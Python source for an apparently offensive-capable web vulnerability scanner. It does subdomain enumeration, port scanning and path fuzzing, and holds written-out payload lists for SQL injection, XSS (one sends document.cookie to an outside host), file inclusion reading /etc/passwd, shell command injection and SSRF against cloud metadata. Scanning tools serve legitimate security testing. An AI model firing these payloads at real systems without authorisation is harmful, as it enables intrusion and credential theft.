#!/usr/bin/env python3
"""
Scanner Core Engine for Mickey.AI Advanced Web VulnScanner.
High-Performance, Concurrency-Optimized Vulnerability & Reconnaissance Engine.
"""

import concurrent.futures
import html
import json
import os
import random
import re
import socket
import ssl
import subprocess
import sys
import threading
import time
import urllib.parse
from datetime import datetime
from typing import Callable, Dict, List, Optional, Set, Tuple

from soc_knowledge_base import enrich_finding

# Use high-performance requests with connection pooling if available
try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
    HAS_REQUESTS = True
except ImportError:
    HAS_REQUESTS = False
    from urllib.error import HTTPError, URLError
    from urllib.request import Request, urlopen

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:126.0) Gecko/20100101 Firefox/126.0",
]


# Suppress insecure HTTPS warnings in security diagnostic scans
try:
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
except Exception:
    pass


class RateLimiter:
    def __init__(self, rate: float = 30.0, burst: int = 60):
        self.rate = rate
        self.burst = burst
        self.tokens = burst
        self.last_time = time.monotonic()
        self._lock = threading.Lock()

    def acquire(self, tokens: int = 1):
        sleep_time = 0.0
        with self._lock:
            now = time.monotonic()
            elapsed = now - self.last_time
            self.tokens = min(self.burst, self.tokens + elapsed * self.rate)
            self.last_time = now
            if self.tokens < tokens:
                sleep_time = (tokens - self.tokens) / self.rate
                self.tokens = 0
            else:
                self.tokens -= tokens
        if sleep_time > 0:
            time.sleep(sleep_time)


# Thread-local storage for HTTP sessions to maximize connection reuse across threads
_thread_local = threading.local()


def get_http_session() -> "requests.Session":
    if not hasattr(_thread_local, "session"):
        session = requests.Session()
        adapter = HTTPAdapter(pool_connections=60, pool_maxsize=60, max_retries=0)
        session.mount("http://", adapter)
        session.mount("https://", adapter)
        _thread_local.session = session
    return _thread_local.session


def get_user_agent():
    return random.choice(USER_AGENTS)


def make_request(url: str, timeout: float = 6.0, headers: dict = None,
                 method: str = "GET", data: bytes = None,
                 allow_redirects: bool = True, cookies: str = None,
                 rate_limiter: RateLimiter = None) -> dict:
    """Optimized HTTP client utilizing connection pooling and socket reuse."""
    if rate_limiter:
        rate_limiter.acquire()

    req_headers = {
        "User-Agent": get_user_agent(),
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.5",
    }
    if headers:
        req_headers.update(headers)
    if cookies:
        req_headers["Cookie"] = cookies

    if HAS_REQUESTS:
        try:
            session = get_http_session()
            resp = session.request(
                method=method,
                url=url,
                headers=req_headers,
                data=data,
                timeout=timeout,
                allow_redirects=allow_redirects,
                verify=False
            )
            return {
                "status": resp.status_code,
                "headers": dict(resp.headers),
                "body": resp.content,
                "text": resp.text,
                "url": resp.url,
                "error": None
            }
        except requests.exceptions.RequestException as e:
            return {"status": 0, "headers": {}, "body": b"", "text": "", "url": url, "error": str(e)}
    else:
        # Fallback urllib
        try:
            from urllib.request import Request, urlopen
            req = Request(url, headers=req_headers, method=method, data=data)
            with urlopen(req, timeout=timeout) as resp:
                content = resp.read()
                return {
                    "status": resp.getcode(),
                    "headers": dict(resp.headers),
                    "body": content,
                    "text": content.decode("utf-8", errors="ignore"),
                    "url": resp.geturl(),
                    "error": None,
                }
        except Exception as e:
            return {"status": 0, "headers": {}, "body": b"", "text": "", "url": url, "error": str(e)}


class SubdomainEnumerator:
    def __init__(self, domain: str, threads: int = 30, rate_limiter: RateLimiter = None, log_cb=None):
        self.domain = domain
        self.threads = threads
        self.rate_limiter = rate_limiter
        self.log = log_cb or (lambda msg, level="info": None)

    def from_crtsh(self) -> Set[str]:
        subs = set()
        try:
            url = f"https://crt.sh/?q=%25.{self.domain}&output=json"
            resp = make_request(url, timeout=3.0, rate_limiter=self.rate_limiter)
            if resp["status"] == 200 and resp["text"]:
                data = json.loads(resp["text"])
                for entry in data:
                    name = entry.get("name_value", "")
                    for n in name.split("\n"):
                        n = n.strip().lstrip("*.").lower()
                        if n and self.domain in n:
                            subs.add(n)
            if subs:
                self.log(f"[crt.sh] Found {len(subs)} subdomains", "success")
        except Exception:
            pass
        return subs

    def from_certspotter(self) -> Set[str]:
        subs = set()
        try:
            url = f"https://api.certspotter.com/v1/issuances?domain={self.domain}&include_subdomains=true&expand=dns_names"
            resp = make_request(url, timeout=3.0, rate_limiter=self.rate_limiter)
            if resp["status"] == 200 and resp["text"]:
                data = json.loads(resp["text"])
                for entry in data:
                    for dns in entry.get("dns_names", []):
                        dns = dns.strip().lstrip("*.").lower()
                        if dns and self.domain in dns:
                            subs.add(dns)
            if subs:
                self.log(f"[CertSpotter] Found {len(subs)} subdomains", "success")
        except Exception:
            pass
        return subs

    def from_wayback_machine(self) -> Set[str]:
        subs = set()
        try:
            url = f"http://web.archive.org/cdx/search/cdx?url=*.{self.domain}/*&output=json&fl=original&collapse=urlkey&limit=3000"
            resp = make_request(url, timeout=3.0, rate_limiter=self.rate_limiter)
            if resp["status"] == 200 and resp["text"]:
                data = json.loads(resp["text"])
                for row in data[1:]:
                    if row:
                        parsed = urllib.parse.urlparse(row[0])
                        hostname = parsed.hostname or ""
                        if hostname and self.domain in hostname:
                            subs.add(hostname.lower())
            if subs:
                self.log(f"[Wayback] Found {len(subs)} subdomains", "success")
        except Exception:
            pass
        return subs

    def from_csp_headers(self, base_url: str = None) -> Set[str]:
        subs = set()
        target = base_url or f"https://{self.domain}/"
        resp = make_request(target, timeout=4.0, rate_limiter=self.rate_limiter)
        if resp["status"] and resp["headers"]:
            csp = resp["headers"].get("Content-Security-Policy", "")
            if csp:
                domains = re.findall(r'https?://([^\s;/]+)', csp)
                for d in domains:
                    d = d.lower().lstrip("*.").rstrip("/")
                    if self.domain in d and d != self.domain:
                        subs.add(d)
                if subs:
                    self.log(f"[CSP] Extracted {len(subs)} subdomains from policy", "success")
        return subs

    def from_dns_bruteforce(self, wordlist: List[str] = None) -> Set[str]:
        if wordlist is None:
            wordlist = ["www", "mail", "ftp", "ssh", "api", "admin", "portal", "vpn",
                        "dev", "staging", "test", "blog", "docs", "support", "cdn",
                        "static", "assets", "img", "css", "js", "webmail", "cpanel",
                        "auth", "login", "account", "cloud", "aws", "app", "demo",
                        "status", "dashboard", "db", "database", "redis", "mysql"]
        subs = set()

        def try_resolve(sub):
            target = f"{sub}.{self.domain}"
            try:
                socket.gethostbyname(target)
                return target
            except socket.gaierror:
                return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=min(40, self.threads * 2)) as ex:
            futures = {ex.submit(try_resolve, s): s for s in wordlist}
            for f in concurrent.futures.as_completed(futures):
                res = f.result()
                if res:
                    subs.add(res)
        if subs:
            self.log(f"[DNS Brute-force] Verified {len(subs)} active subdomains", "success")
        return subs

    def resolve_all(self, subs: Set[str]) -> Set[Tuple[str, str]]:
        resolved = set()

        def resolve(sub):
            try:
                return sub, socket.gethostbyname(sub)
            except socket.gaierror:
                return None

        with concurrent.futures.ThreadPoolExecutor(max_workers=min(50, self.threads * 2)) as ex:
            futures = {ex.submit(resolve, s): s for s in subs}
            for f in concurrent.futures.as_completed(futures):
                res = f.result()
                if res:
                    resolved.add(res)
        return resolved

    def enumerate(self, base_url: str = None) -> Set[Tuple[str, str]]:
        all_subs = set()
        # Concurrently run all OSINT sources in parallel with DNS brute-force
        with concurrent.futures.ThreadPoolExecutor(max_workers=5) as ex:
            futures = [
                ex.submit(self.from_crtsh),
                ex.submit(self.from_certspotter),
                ex.submit(self.from_wayback_machine),
                ex.submit(self.from_csp_headers, base_url),
                ex.submit(self.from_dns_bruteforce)
            ]
            for f in concurrent.futures.as_completed(futures):
                try:
                    all_subs.update(f.result())
                except Exception:
                    pass

        all_subs = {s.lower().lstrip("*.") for s in all_subs if s and self.domain in s}
        all_subs.discard(self.domain)
        top_subs = set(list(all_subs)[:100])
        resolved = self.resolve_all(top_subs)
        return resolved

    def from_dns_records(self) -> Dict[str, List[str]]:
        records = {"A": [], "AAAA": [], "MX": [], "NS": [], "TXT": [], "CNAME": []}
        try:
            import dns.resolver
            for rtype in records:
                try:
                    answers = dns.resolver.resolve(self.domain, rtype, lifetime=3)
                    records[rtype] = [str(rdata) for rdata in answers]
                except Exception:
                    pass
        except ImportError:
            for rtype in ["A", "MX", "NS", "TXT"]:
                try:
                    result = subprocess.run(["dig", "+short", self.domain, rtype], capture_output=True, text=True, timeout=2)
                    if result.returncode == 0:
                        lines = [l.strip() for l in result.stdout.strip().split("\n") if l.strip()]
                        records[rtype] = lines
                except Exception:
                    pass
        return records


class PortScanner:
    PORTS_DB = {
        80: "HTTP", 443: "HTTPS", 8080: "HTTP-Alt", 8443: "HTTPS-Alt",
        8000: "HTTP-Dev", 8888: "HTTP-Alt2", 9090: "HTTP-Alt3",
        25: "SMTP", 465: "SMTPS", 587: "SMTP-Submit", 110: "POP3",
        995: "POP3S", 143: "IMAP", 993: "IMAPS",
        22: "SSH", 23: "Telnet", 3389: "RDP", 5900: "VNC",
        3306: "MySQL", 5432: "PostgreSQL", 1433: "MSSQL",
        1521: "Oracle-TNS", 6379: "Redis", 27017: "MongoDB",
        9200: "Elasticsearch", 21: "FTP", 445: "SMB",
        53: "DNS", 3000: "Grafana/Node", 5601: "Kibana",
        6443: "Kubernetes-API", 2375: "Docker-API", 8500: "Consul",
        8081: "Nexus", 9092: "Kafka"
    }

    def __init__(self, host: str, threads: int = 60, full_range: bool = False, log_cb=None):
        self.host = host
        self.threads = max(40, threads)
        self.full_range = full_range
        self.log = log_cb or (lambda msg, level="info": None)

    def scan_port(self, port: int) -> Optional[Tuple[int, str, str]]:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.6)  # Fast connection timeout for high throughput
            res = s.connect_ex((self.host, port))
            if res == 0:
                banner = ""
                try:
                    s.send(b"\r\n")
                    banner = s.recv(128).decode("utf-8", errors="ignore").strip()
                except Exception:
                    pass
                service = self.PORTS_DB.get(port, "")
                if not service:
                    try:
                        service = socket.getservbyport(port, "tcp")
                    except OSError:
                        service = "unknown"
                s.close()
                return port, service, banner[:80]
        except Exception:
            pass
        return None

    def scan(self) -> List[Tuple[int, str, str]]:
        ports_to_scan = sorted(list(self.PORTS_DB.keys()))
        if self.full_range:
            ports_to_scan = sorted(set(ports_to_scan + list(range(1, 1024))))

        open_ports = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=self.threads) as ex:
            futures = {ex.submit(self.scan_port, p): p for p in ports_to_scan}
            for f in concurrent.futures.as_completed(futures):
                res = f.result()
                if res:
                    open_ports.append(res)
                    self.log(f"[Port Scan] Open port: {res[0]}/tcp ({res[1]})", "success")
        open_ports.sort(key=lambda x: x[0])
        return open_ports


def sslyze_analysis(host: str, port: int = 443) -> List[Dict]:
    findings = []
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = True
        ctx.verify_mode = ssl.CERT_REQUIRED
        with socket.create_connection((host, port), timeout=5) as sock:
            with ctx.wrap_socket(sock, server_hostname=host) as ssock:
                version = ssock.version()
                cipher = ssock.cipher()
                cert = ssock.getpeercert()
                if version in ("TLSv1", "TLSv1.1"):
                    findings.append({"severity": "CRITICAL", "type": "SSL/TLS", "id": "ssl_deprecated", "detail": f"Deprecated TLS version in use: {version}"})
                elif version == "TLSv1.3":
                    findings.append({"severity": "INFO", "type": "SSL/TLS", "id": "ssl_modern", "detail": f"Modern secure TLS version: {version}"})
                cipher_name, cipher_bits, _ = cipher
                if cipher_bits < 128:
                    findings.append({"severity": "HIGH", "type": "SSL/TLS", "id": "ssl_weak_cipher", "detail": f"Weak cipher negotiation: {cipher_name} ({cipher_bits} bits)"})
                else:
                    findings.append({"severity": "INFO", "type": "SSL/TLS", "id": "ssl_cipher", "detail": f"Negotiated Cipher: {cipher_name} ({cipher_bits} bits)"})
                if cert:
                    not_after = cert.get("notAfter", "")
                    if not_after:
                        try:
                            expiry = datetime.strptime(not_after, "%b %d %H:%M:%S %Y %Z")
                            if expiry < datetime.now():
                                findings.append({"severity": "HIGH", "type": "SSL/TLS", "id": "ssl_expired", "detail": f"SSL certificate expired on {not_after}"})
                        except Exception:
                            pass
                    cn = ""
                    for attr_set in cert.get("subject", []):
                        for attr in attr_set:
                            if attr[0] == "commonName":
                                cn = attr[1]
                    sans = [ext[1] for ext in cert.get("subjectAltName", []) if ext[0] == "DNS"]
                    if host not in cn and host not in sans:
                        findings.append({"severity": "MEDIUM", "type": "SSL/TLS", "id": "ssl_hostname_mismatch", "detail": f"Certificate CN={cn} does not match target host {host}"})
    except ssl.SSLError as e:
        findings.append({"severity": "HIGH", "type": "SSL/TLS", "id": "ssl_error", "detail": f"SSL error: {e}"})
    except Exception as e:
        findings.append({"severity": "MEDIUM", "type": "SSL/TLS", "id": "ssl_connection_error", "detail": f"SSL inspection error: {e}"})
    return findings


def check_security_headers(response: dict) -> List[Dict]:
    findings = []
    headers = response.get("headers", {})
    checks = {
        "Strict-Transport-Security": ("MEDIUM", "missing_hsts", "Missing HSTS header — SSL stripping risk"),
        "Content-Security-Policy": ("HIGH", "missing_csp", "Missing CSP header — Cross-Site Scripting (XSS) mitigation absent"),
        "X-Content-Type-Options": ("MEDIUM", "missing_xcto", "Missing X-Content-Type-Options — MIME sniffing enabled"),
        "X-Frame-Options": ("MEDIUM", "missing_xfo", "Missing X-Frame-Options — Clickjacking possible"),
        "Referrer-Policy": ("LOW", "missing_referrer", "Missing Referrer-Policy header"),
        "Permissions-Policy": ("LOW", "missing_permissions", "Missing Permissions-Policy header"),
    }
    for h, (sev, fid, desc) in checks.items():
        if h not in headers:
            findings.append({"severity": sev, "type": "Security Header", "id": fid, "detail": desc})

    hsts = headers.get("Strict-Transport-Security", "")
    if hsts:
        m = re.search(r'max-age=(\d+)', hsts)
        if m and int(m.group(1)) < 31536000:
            findings.append({"severity": "LOW", "type": "Security Header", "id": "hsts_short", "detail": f"HSTS max-age is {m.group(1)}s (recommended >= 31536000s / 1 year)"})
        if "includeSubDomains" not in hsts:
            findings.append({"severity": "LOW", "type": "Security Header", "id": "hsts_no_sub", "detail": "HSTS missing includeSubDomains directive"})

    csp = headers.get("Content-Security-Policy", "")
    if csp:
        if "unsafe-inline" in csp:
            findings.append({"severity": "HIGH", "type": "Security Header", "id": "csp_unsafe_inline", "detail": "CSP contains 'unsafe-inline' — reduces XSS protection effectiveness"})
        if "*" in csp and "default-src" in csp:
            findings.append({"severity": "MEDIUM", "type": "Security Header", "id": "csp_wildcard", "detail": "CSP wildcard (*) present in core directives"})

    server = headers.get("Server", "")
    if server:
        findings.append({"severity": "MEDIUM", "type": "Info Disclosure", "id": "server_header", "detail": f"Server header banner exposed: {server}"})
    x_powered = headers.get("X-Powered-By", "")
    if x_powered:
        findings.append({"severity": "MEDIUM", "type": "Info Disclosure", "id": "x_powered", "detail": f"X-Powered-By technology signature exposed: {x_powered}"})

    acao = headers.get("Access-Control-Allow-Origin", "")
    if acao:
        if acao.strip() == "*":
            findings.append({"severity": "MEDIUM", "type": "CORS", "id": "cors_wildcard", "detail": "Wildcard CORS origin (*) configured"})
        elif acao.strip() == "null":
            findings.append({"severity": "HIGH", "type": "CORS", "id": "cors_null", "detail": "Insecure CORS origin 'null' allowed"})

    set_cookie = headers.get("Set-Cookie", "")
    if set_cookie:
        if "HttpOnly" not in set_cookie:
            findings.append({"severity": "MEDIUM", "type": "Cookie Security", "id": "cookie_no_httponly", "detail": "Set-Cookie missing HttpOnly flag"})
        if "Secure" not in set_cookie:
            findings.append({"severity": "HIGH", "type": "Cookie Security", "id": "cookie_no_secure", "detail": "Set-Cookie missing Secure flag"})
        if "SameSite" not in set_cookie:
            findings.append({"severity": "LOW", "type": "Cookie Security", "id": "cookie_no_samesite", "detail": "Set-Cookie missing SameSite attribute"})

    return findings


def check_open_redirect(base_url: str, rate_limiter: RateLimiter = None) -> List[Dict]:
    findings = []
    evil = "https://example.com"
    for param in ["url", "redirect", "next", "return", "dest", "target"]:
        test_url = f"{base_url}?{param}={evil}"
        resp = make_request(test_url, timeout=4.0, allow_redirects=False, rate_limiter=rate_limiter)
        loc = resp.get("headers", {}).get("Location", "")
        if loc.startswith(evil) or evil in loc:
            findings.append({
                "severity": "MEDIUM",
                "type": "Open Redirect",
                "id": "open_redirect",
                "url": test_url,
                "detail": f"Unvalidated Open Redirect: Parameter '{param}' redirects to arbitrary external URL '{loc}'"
            })
            break
    return findings


def check_email_dns_security(domain: str) -> List[Dict]:
    findings = []
    try:
        import dns.resolver
        # Check SPF
        try:
            txt_records = dns.resolver.resolve(domain, "TXT", lifetime=3)
            spf_found = False
            for rdata in txt_records:
                txt = str(rdata)
                if "v=spf1" in txt:
                    spf_found = True
                    if "+all" in txt or "?all" in txt:
                        findings.append({
                            "severity": "HIGH",
                            "type": "Email / DNS Security",
                            "id": "spf_permissive",
                            "detail": f"Insecure SPF policy '{txt[:60]}' permits arbitrary IP spoofing"
                        })
                    break
            if not spf_found:
                findings.append({
                    "severity": "MEDIUM",
                    "type": "Email / DNS Security",
                    "id": "missing_spf",
                    "detail": "Missing SPF record — domain vulnerable to email spoofing and phishing attacks"
                })
        except Exception:
            findings.append({
                "severity": "MEDIUM",
                "type": "Email / DNS Security",
                "id": "missing_spf",
                "detail": "Missing SPF record — domain vulnerable to email spoofing and phishing attacks"
            })

        # Check DMARC
        try:
            dmarc = dns.resolver.resolve(f"_dmarc.{domain}", "TXT", lifetime=3)
            dmarc_found = False
            for rdata in dmarc:
                txt = str(rdata)
                if "v=DMARC1" in txt:
                    dmarc_found = True
                    if "p=none" in txt:
                        findings.append({
                            "severity": "MEDIUM",
                            "type": "Email / DNS Security",
                            "id": "dmarc_none",
                            "detail": "DMARC policy set to 'p=none' (monitoring only) — spoofed emails are not rejected"
                        })
                    break
            if not dmarc_found:
                findings.append({
                    "severity": "MEDIUM",
                    "type": "Email / DNS Security",
                    "id": "missing_dmarc",
                    "detail": "Missing DMARC policy (_dmarc record) — domain vulnerable to CEO fraud & email phishing"
                })
        except Exception:
            findings.append({
                "severity": "MEDIUM",
                "type": "Email / DNS Security",
                "id": "missing_dmarc",
                "detail": "Missing DMARC policy (_dmarc record) — domain vulnerable to CEO fraud & email phishing"
            })
    except Exception:
        pass
    return findings


ADVANCED_PATHS = [
    "/admin", "/admin/", "/admin/login", "/admin/panel", "/administrator",
    "/backend", "/manager", "/management", "/wp-admin", "/joomla/administrator",
    "/drupal/admin", "/cpanel", "/whm", "/plesk",
    "/.git/", "/.git/config", "/.git/HEAD", "/.env", "/.env.example",
    "/.ds_store", "/.svn/", "/.svn/entries",
    "/config/", "/config.php", "/config.xml", "/configuration.php",
    "/settings/", "/setup/", "/install/", "/installation/",
    "/wp-config.php", "/wp-config.bak",
    "/phpinfo.php", "/info.php", "/test.php", "/test/",
    "/server-status", "/server-info",
    "/api/", "/api/v1/", "/api/v2/", "/api/v3/",
    "/swagger", "/swagger.json", "/swagger-ui", "/swaggerui",
    "/api-docs", "/openapi.json", "/graphql", "/graphiql",
    "/.aws/", "/aws/", "/s3/", "/bucket/",
    "/docker-compose.yml", "/Dockerfile", "/kubernetes/",
    "/.kube/config", "/kubeconfig",
    "/jenkins/", "/jenkins/login",
    "/debug/", "/debug/default/view",
    "/actuator", "/actuator/health", "/actuator/info", "/actuator/env",
    "/actuator/beans", "/actuator/mappings",
    "/console/", "/whitelabel/",
    "/.well-known/", "/.well-known/security.txt",
    "/security.txt", "/robots.txt", "/sitemap.xml", "/crossdomain.xml",
    "/login", "/logout", "/register", "/forgot-password", "/reset-password",
    "/profile", "/account", "/user", "/users",
    "/upload", "/uploads", "/download", "/downloads",
    "/file", "/files", "/assets", "/static", "/public",
    "/backup", "/backups", "/dump", "/export",
    "/tmp", "/temp", "/cache", "/log", "/logs", "/error",
    "/phpmyadmin", "/phpPgAdmin", "/adminer",
    "/index.php?page=", "/index.php?file=", "/index.php?path=",
    "/?url=", "/?redirect=", "/?next=", "/?callback=",
    "/?name={{7*7}}",
    "/graphql?query={__schema{types{name}}}",
]

EXTENDED_PATHS = ADVANCED_PATHS + [f"/{w}" for w in [
    "dashboard", "portal", "app", "api", "v1", "v2", "v3", "beta", "alpha",
    "demo", "dev", "staging", "prod", "production", "development",
    "internal", "external", "public", "private", "secure",
    "health", "status", "monitor", "metrics", "ping",
    "search", "query", "webhook", "callback",
    "proxy", "gateway", "bridge", "relay",
    "sso", "oauth", "oauth2", "openid", "connect",
    "token", "session", "sessions",
    "version", "info", "about", "contact",
    "help", "faq", "docs",
    "hello", "healthcheck", "healthz", "readyz",
]]


def path_fuzzer(base_url: str, paths: List[str] = None, threads: int = 35,
                rate_limiter: RateLimiter = None, log_cb=None) -> List[Tuple[int, int, str, str]]:
    if paths is None:
        paths = EXTENDED_PATHS
    found = []
    log = log_cb or (lambda msg, level="info": None)

    def check_path(path: str):
        url = base_url.rstrip("/") + path
        resp = make_request(url, timeout=5.0, rate_limiter=rate_limiter)
        if resp["status"] == 0 or resp["status"] == 404:
            return None
        code = resp["status"]
        length = len(resp["body"])
        text = resp["text"].lower()
        tech = ""
        if "swagger" in text or "openapi" in text: tech = "[Swagger]"
        elif "graphql" in text or "graphiql" in text: tech = "[GraphQL]"
        elif "actuator" in text: tech = "[Spring Actuator]"
        elif "phpmyadmin" in text: tech = "[phpMyAdmin]"
        elif "wordpress" in text or "wp-" in text: tech = "[WordPress]"
        desc = {200: "OK", 201: "Created", 301: "Redirect", 302: "Found",
                401: "Unauthorized", 403: "Forbidden", 405: "Not Allowed",
                500: "Server Error"}.get(code, "")
        return code, length, url, desc + (" " + tech if tech else "")

    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
        futures = {ex.submit(check_path, p): p for p in paths}
        for f in concurrent.futures.as_completed(futures):
            res = f.result()
            if res:
                found.append(res)
                lvl = "warning" if res[0] in (401, 403) else "success"
                log(f"[Endpoint] [{res[0]}] {res[2]} ({res[1]} bytes)", lvl)
    found.sort(key=lambda x: (x[0], x[1]))
    return found


class WebVulnEngine:
    def __init__(self, base_url: str, rate_limiter: RateLimiter = None, log_cb=None):
        self.base_url = base_url.rstrip("/")
        self.rate_limiter = rate_limiter
        self.log = log_cb or (lambda msg, level="info": None)

    def test_sqli(self, url: str, param: str = "id") -> List[Dict]:
        findings = []
        test_url = f"{url}?{param}="
        payloads = ["'", "''", "`", "' OR '1'='1", "' OR 1=1--", "1' AND 1=1--",
                    "1' AND 1=2--", "' UNION SELECT NULL--", "' UNION SELECT 1,2,3--",
                    "\" OR \"1\"=\"1", "1 AND SLEEP(3)", "' AND SLEEP(3)--",
                    "1' AND (SELECT * FROM (SELECT(SLEEP(3)))a)--",
                    "1' AND BENCHMARK(5000000,MD5('test'))--"]
        errors = ["sql", "mysql", "sqlite", "postgresql", "ora-", "oracle",
                  "syntax error", "unclosed", "quotation", "warning: mysql",
                  "odbc", "driver", "mysqli", "pg_query", "sqlsrv"]
        for payload in payloads:
            resp = make_request(test_url + urllib.parse.quote(payload), timeout=5.0, rate_limiter=self.rate_limiter)
            if resp["status"] and resp["text"]:
                text = resp["text"].lower()
                for err in errors:
                    if err in text:
                        findings.append({"severity": "HIGH", "type": "SQL Injection", "id": "sqli_error",
                                         "url": test_url + urllib.parse.quote(payload),
                                         "detail": f"Error-based SQLi: {payload} (keyword: {err})"})
                        break
        return findings

    def test_xss(self, url: str, param: str = "q") -> List[Dict]:
        findings = []
        payloads = [('<script>alert(1)</script>', "reflected_xss"),
                    ('<img src=x onerror=alert(1)>', "reflected_xss_img"),
                    ('<svg onload=alert(1)>', "reflected_xss_svg"),
                    ('" onmouseover="alert(1)', "reflected_xss_event"),
                    ('{{7*7}}', "ssti_check"),
                    ('<script>fetch("https://x.com/?"+document.cookie)</script>', "reflected_xss_exfil")]
        for payload, vid in payloads:
            test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            resp = make_request(test_url, timeout=5.0, rate_limiter=self.rate_limiter)
            if resp["status"] and resp["text"]:
                body = resp["text"]
                if payload in body and vid != "ssti_check":
                    findings.append({"severity": "HIGH", "type": "XSS", "id": vid,
                                     "url": test_url, "detail": f"Reflected XSS: {payload[:50]}"})
                if vid == "ssti_check" and "49" in body and "7*7" not in body:
                    findings.append({"severity": "CRITICAL", "type": "SSTI", "id": "ssti",
                                     "url": test_url, "detail": "SSTI: {{7*7}} evaluated to 49"})
        return findings

    def test_lfi_rfi(self, url: str, param: str = "file") -> List[Dict]:
        findings = []
        payloads = [("/etc/passwd", "root:"), ("../../../etc/passwd", "root:"),
                    ("....//....//....//etc/passwd", "root:"),
                    ("/windows/win.ini", "[fonts]"),
                    ("../../../../../../windows/win.ini", "[fonts]"),
                    ("php://filter/convert.base64-encode/resource=index", "PD9waHA")]
        for payload, ind in payloads:
            test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            resp = make_request(test_url, timeout=5.0, rate_limiter=self.rate_limiter)
            if resp["status"] and resp["text"]:
                if ind in resp["text"]:
                    findings.append({"severity": "CRITICAL", "type": "LFI", "id": "lfi",
                                     "url": test_url, "detail": f"LFI confirmed: {payload} returned '{ind}'"})
        return findings

    def test_command_injection(self, url: str, param: str = "host") -> List[Dict]:
        findings = []
        payloads = [(";id", "uid="), ("|id", "uid="), ("`id`", "uid="),
                    ("$(id)", "uid="), (";whoami", ""), ("|ls -la", "total"),
                    (";cat /etc/passwd", "root:"), (";sleep 3", ""),
                    ("|sleep 3", ""), ("`sleep 3`", "")]
        for payload, ind in payloads:
            test_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            start = time.time()
            resp = make_request(test_url, timeout=6.0, rate_limiter=self.rate_limiter)
            elapsed = time.time() - start
            if resp["status"] and resp["text"]:
                if ind and ind in resp["text"]:
                    findings.append({"severity": "CRITICAL", "type": "Command Injection", "id": "cmd_injection",
                                     "url": test_url, "detail": f"Cmd injection: {payload} executed, output contains '{ind}'"})
                elif "sleep" in payload and elapsed >= 3:
                    findings.append({"severity": "CRITICAL", "type": "Command Injection", "id": "cmd_injection_time",
                                     "url": test_url, "detail": f"Time-based cmd injection: {payload} caused {elapsed:.1f}s delay"})
        return findings

    def test_ssrf(self, url: str, param: str = "url") -> List[Dict]:
        findings = []
        targets = [("http://169.254.169.254/latest/meta-data/", "ec2", "AWS Metadata"),
                   ("http://127.0.0.1:22/", "SSH", "Internal SSH"),
                   ("http://127.0.0.1:3306/", "mysql", "Internal MySQL"),
                   ("http://127.0.0.1/", "127.0.0.1", "Localhost"),
                   ("file:///etc/passwd", "root:", "File protocol")]
        for t, ind, desc in targets:
            test_url = f"{url}?{param}={urllib.parse.quote(t)}"
            resp = make_request(test_url, timeout=6.0, rate_limiter=self.rate_limiter)
            if resp["status"] and resp["text"] and ind.lower() in resp["text"].lower():
                findings.append({"severity": "CRITICAL", "type": "SSRF", "id": "ssrf",
                                 "url": test_url, "detail": f"SSRF: {desc} accessible ({ind} found)"})
        return findings

    def test_host_header_injection(self) -> List[Dict]:
        findings = []
        malicious = "evil.com"
        resp = make_request(self.base_url, timeout=5.0, headers={"Host": malicious}, rate_limiter=self.rate_limiter)
        if resp["status"] and resp["text"] and malicious in resp["text"].lower():
            findings.append({"severity": "MEDIUM", "type": "Host Header Injection", "id": "host_header",
                             "url": self.base_url, "detail": f"Host header injection: '{malicious}' reflected in response"})
        return findings

    def run_all(self, discovered_endpoints: List[Tuple[int, int, str, str]] = None, threads: int = 35) -> List[Dict]:
        all_findings = []
        targets_to_test = [self.base_url]
        if discovered_endpoints:
            for _, _, ep_url, _ in discovered_endpoints[:15]:
                if "?" in ep_url or any(x in ep_url.lower() for x in ["api", "login", "search", "page", "view"]):
                    targets_to_test.append(ep_url.split("?")[0])

        targets_to_test = list(dict.fromkeys(targets_to_test))

        params = ["id", "q", "file", "page", "name", "url", "cat", "dir", "include", "path", "host", "next", "redirect", "template"]
        tasks = []
        for target in targets_to_test:
            for param in params:
                tasks.append((self.test_sqli, (target, param)))
                tasks.append((self.test_xss, (target, param)))
                tasks.append((self.test_lfi_rfi, (target, param)))
                tasks.append((self.test_command_injection, (target, param)))
                tasks.append((self.test_ssrf, (target, param)))
        tasks.append((self.test_host_header_injection, ()))

        with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
            futures = [ex.submit(fn, *args) for fn, args in tasks]
            for f in concurrent.futures.as_completed(futures):
                try:
                    res = f.result()
                    if res:
                        all_findings.extend(res)
                except Exception:
                    pass
        return all_findings


def advanced_tech_fingerprinting(url: str, rate_limiter: RateLimiter = None) -> Dict[str, str]:
    tech = {}
    resp = make_request(url, timeout=4.0, rate_limiter=rate_limiter)
    if not resp["status"]:
        return tech
    headers, body = resp["headers"], resp["text"]

    server = headers.get("Server", "")
    if "apache" in server.lower():
        m = re.search(r'Apache/(\d+\.\d+(?:\.\d+)?)', server)
        tech["Web Server"] = f"Apache {m.group(1) if m else ''}".strip()
    elif "nginx" in server.lower():
        m = re.search(r'nginx/(\d+\.\d+(?:\.\d+)?)', server)
        tech["Web Server"] = f"Nginx {m.group(1) if m else ''}".strip()
    elif "cloudflare" in server.lower():
        tech["Web Server"] = "Cloudflare"
    elif server:
        tech["Web Server"] = server.strip()

    x_powered = headers.get("X-Powered-By", "")
